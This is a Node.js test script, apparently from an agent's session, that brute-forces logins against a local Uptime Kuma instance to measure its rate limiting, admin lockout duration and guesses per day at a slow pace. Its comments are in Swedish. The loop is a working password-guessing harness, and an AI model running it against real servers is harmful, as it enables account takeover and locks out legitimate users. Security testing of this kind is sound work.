// Exploratory brute force session against a local Uptime Kuma (port 3099)
const { io } = require("/home/claude/e2e/uk/node_modules/socket.io-client");
const URL = "http://localhost:3099";
const USER = "admin", PASS = "Rätt-lösen0rd!2026";
const t0 = Date.now(); const ts = () => ((Date.now() - t0) / 1000).toFixed(1).padStart(5) + "s";
class Client {
    constructor(name) { this.name = name; this.s = io(URL, { transports: ["websocket"], forceNew: true }); }
    ready() { return this.s.connected ? Promise.resolve() : new Promise(r => this.s.once("connect", r)); }
    emit(ev, ...args) { return new Promise(r => this.s.emit(ev, ...args, r)); }
    login(password) { return this.emit("login", { username: USER, password, token: "" }); }
    close() { this.s.close(); }
}
(async () => {
    const admin = new Client("admin"); await admin.ready();
    console.log(ts(), "admin ansluten (konto skapat tidigare med starkt lösenord)");
    const attacker = new Client("angripare"); await attacker.ready();
    // 1. Brute force 40 gissningar så snabbt som möjligt
    let firstBlock = null, wrong = 0, blocked = 0;
    for (let i = 1; i <= 40; i++) {
        const r = await attacker.login("gissning" + i);
        if (r.msg && /Too frequently/.test(r.msg)) { blocked++; if (!firstBlock) firstBlock = i; }
        else wrong++;
    }
    console.log(ts(), `angripare: 40 gissningar, ${wrong} prövades mot lösenordet, ${blocked} stoppades, första stopp vid försök ${firstBlock}`);
    // 2. Den riktiga admin loggar in med RÄTT lösenord från en annan anslutning
    const r2 = await admin.login(PASS);
    console.log(ts(), "admin med rätt lösenord direkt efter:", r2.ok ? "INLOGGAD" : "STOPPAD: " + r2.msg);
    // 3. Hur länge dröjer det innan admin kommer in?
    let waited = 0;
    while (true) {
        await new Promise(r => setTimeout(r, 5000)); waited += 5;
        const r3 = await admin.login(PASS);
        if (r3.ok) { console.log(ts(), `admin kom in efter ${waited} s`); break; }
        if (waited > 120) { console.log(ts(), "admin fortfarande utelåst efter 120 s"); break; }
    }
    // 4. Angriparen fortsätter i lugn takt: hur många gissningar per minut släpps igenom?
    let tried = 0; const end = Date.now() + 20000;
    while (Date.now() < end) {
        const r = await attacker.login("lugn" + tried);
        if (!(r.msg && /Too frequently/.test(r.msg))) tried++;
        await new Promise(r => setTimeout(r, 200));
    }
    console.log(ts(), `angripare i lugn takt: ${tried} gissningar prövades på 20 s (≈ ${tried * 3}/min, ≈ ${tried * 3 * 60 * 24} per dygn)`);
    admin.close(); attacker.close(); process.exit(0);
})();
